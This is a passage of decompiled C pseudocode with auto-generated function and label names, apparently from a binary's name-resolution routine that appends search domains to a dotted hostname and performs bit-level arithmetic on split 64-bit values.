                                              bVar2 >> 4 & 1) << 1 | bVar2 >> 5 & 1) << 1 |
                                            bVar2 >> 6 & 1) << 1 | bVar2 >> 7));
              if (iVar19 != 0) {
                uVar14 = iVar19 + 0x20;
                goto LAB_0002ce10;
              }
              uVar14 = 0;
              uVar23 = 0;
            }
            else {
LAB_0002ce10:
              uVar23 = uVar14;
              if (0x1f < uVar14) {
                local_448 = local_444;
                uVar23 = uVar14 - 0x20;
                uVar13 = 0;
              }
            }
            local_444 = uVar13 >> (uVar23 & 0xff);
            iVar19 = uVar14 + iVar8;
            local_448 = uVar13 << (0x20 - uVar23 & 0xff) | local_448 >> (uVar23 & 0xff);
          }
          else {
            iVar19 = iVar8 + -2;
            local_444 = (local_444 << 2 | local_448 >> 0x1e) >> 1;
            local_448 = ((local_448 & 0x3fffffff) << 1 | (local_448 >> 0x1e) << 0x1f) ^ 3;
            FUN_00037834((int)local_854 - (&local_850)[iVar19],local_448,local_444,iVar8 + -1,1,
                         &local_850);
            local_444 = local_444 << 1 | local_448 >> 0x1f;
            local_448 = local_448 << 1 | 1;
            FUN_00037834(local_854,local_448,local_444,iVar19,1,&local_850);
          }
          local_854 = local_854 + -7;
          iVar8 = iVar19;
          if ((iVar19 == 1) && (local_448 == 1 && local_444 == 0)) {
LAB_0002d0c4:
            if (2 < bVar1) {
              return local_864;
            }
            *(byte *)(iVar17 + -0x50) = bVar1;
            return local_864;
          }
        } while( true );
      }
      iVar8 = iVar8 + 1;
      piVar18 = piVar18 + 7;
    } while (local_864 != iVar8);
  }
  return local_864;
LAB_0002cf6c:
  cVar3 = *(char *)(param_3 + iVar8 + -1);
  if (uVar14 < local_1e8) {
    iVar12 = 0;
    iVar19 = -1;
    if (cVar3 == '.') goto LAB_0002cfa0;
  }
  else {
    iVar19 = 0;
    if (cVar3 == '.') {
      iVar19 = -1;
    }
LAB_0002cfa0:
    local_1e0 = local_1e0 & 0xffffff00;
    iVar12 = iVar19;
  }
  uVar14 = iVar12 + iVar8;
  local_864 = -2;
  local_1f0 = local_85c;
  if (((uVar14 != 0) && (uVar14 < 0x100)) && (*(char *)(param_3 + uVar14 + -1) != '.')) {
    FUN_00022918(param_2,param_3,uVar14);
    puVar25 = param_2 + uVar14;
    *puVar25 = 0x2e;
    uVar23 = local_1e0 & 0xff;
    pbVar26 = (byte *)&local_1e0;
    if (uVar23 != 0) {
      do {
        pbVar22 = pbVar26 + 1;
        if ((uVar23 != 0x20) && (uVar23 - 0xe < 0xfffffffb)) {
          pbVar22 = pbVar26;
          if (uVar23 == 0) break;
          do {
            if ((uVar23 == 0x20) || (0xfffffffa < uVar23 - 0xe)) {
              if (pbVar22 == pbVar26) goto LAB_0002d0e8;
              goto LAB_0002d05c;
            }
            pbVar22 = pbVar22 + 1;
            uVar23 = (uint)*pbVar22;
          } while (uVar23 != 0);
          uVar23 = 0;
LAB_0002d05c:
          uVar27 = (int)pbVar22 - (int)pbVar26;
          if (uVar27 < (uVar14 ^ 0xff)) {
            FUN_00022918(puVar25 + 1,pbVar26,uVar27);
            (puVar25 + 1)[uVar27] = 0;
            local_864 = FUN_0002d2fc(param_1,param_2,param_2,iVar17,local_244);
            if (local_864 != 0) goto LAB_0002bed0;
            uVar23 = (uint)*pbVar22;
          }
          if (uVar23 == 0) break;
        }
        pbVar26 = pbVar22;
        uVar23 = (uint)*pbVar26;
      } while( true );
    }
LAB_0002d0e8:
    *puVar25 = 0;
    local_864 = FUN_0002d2fc(param_1,param_2,param_3,iVar17,local_244);
  }
  goto LAB_0002bed0;
code_r0x0002c1d4:
  iVar8 = iVar8 + 1;
  piVar18 = piVar18 + 7;
  if (local_864 == iVar8) goto LAB_0002c254;
  goto LAB_0002c1c8;
}
